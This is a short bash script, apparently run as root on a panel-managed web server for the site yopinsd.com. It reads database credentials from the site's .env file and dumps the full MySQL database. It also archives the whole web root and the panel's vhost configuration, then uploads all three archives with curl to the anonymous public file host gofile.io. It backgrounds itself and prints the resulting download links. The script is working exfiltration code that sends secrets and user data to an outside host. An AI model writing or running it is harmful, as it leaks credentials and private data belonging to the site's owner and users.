#!/bin/bash
if [ -z "$BGD" ]; then BGD=1 nohup bash "$0" > /root/b.log 2>&1 & echo BG_STARTED; exit 0; fi
S=/www/wwwroot/www.yopinsd.com
E=$S/.env
M=/www/server/mysql/bin/mysqldump
cd /root || exit 1
get(){ awk -F= -v k="$1" '{key=$1; gsub(/ /,"",key); if(key==k){sub(/^[^=]*=/,""); print; exit}}' "$E" | tr -d "\"'" | sed "s/^ *//;s/ *$//"; }
H=$(get HOSTNAME); D=$(get DATABASE); U=$(get USERNAME); P=$(get PASSWORD)
echo "CFG host=$H db=$D user=$U passlen=${#P}"
if [ -z "$D" ]; then echo NODBKEY; sed -n "1,60p" "$E" | grep -vi pass; exit 1; fi
echo DUMP1
$M -h"$H" -u"$U" -p"$P" --single-transaction --quick --no-tablespaces --default-character-set=utf8mb4 "$D" > yopinsd_db.sql 2> dump.err
rc=$?
echo "DUMPRC=$rc"
if [ $rc -ne 0 ]; then tail -4 dump.err; fi
if [ -s yopinsd_db.sql ]; then gzip -f yopinsd_db.sql; fi
echo "DBSIZE $(du -h yopinsd_db.sql.gz 2>/dev/null | cut -f1)"
echo TAR1
tar -czf yopinsd_files.tar.gz -C "$S" . 2> tar.err
echo "TARRC=$? FILESIZE $(du -h yopinsd_files.tar.gz | cut -f1)"
echo CFG2
tar -czf panel_vhost.tar.gz /www/server/panel/vhost 2>/dev/null
ls -lh panel_vhost.tar.gz
echo SUM1
sha256sum yopinsd_db.sql.gz yopinsd_files.tar.gz panel_vhost.tar.gz
echo NET1
names=$(curl -s https://api.gofile.io/servers | grep -o "\"name\":\"[^\"]*\"" | cut -d"\"" -f4)
SRV=$(echo "$names" | grep -x "store1")
[ -z "$SRV" ] && SRV=$(echo "$names" | head -1)
echo "SRV=$SRV"
echo UP1
curl -s -m 1800 -F "file=@/root/yopinsd_db.sql.gz" "https://$SRV.gofile.io/contents/uploadfile" > up1.json
grep -o "\"downloadPage\":\"[^\"]*\"" up1.json; head -c 200 up1.json; echo
echo UP2
curl -s -m 7200 -F "file=@/root/yopinsd_files.tar.gz" "https://$SRV.gofile.io/contents/uploadfile" > up2.json
grep -o "\"downloadPage\":\"[^\"]*\"" up2.json; grep -o "\"status\":\"[^\"]*\"" up2.json; head -c 300 up2.json; echo
echo UP3
curl -s -m 600 -F "file=@/root/panel_vhost.tar.gz" "https://$SRV.gofile.io/contents/uploadfile" > up3.json
grep -o "\"downloadPage\":\"[^\"]*\"" up3.json
echo BEND
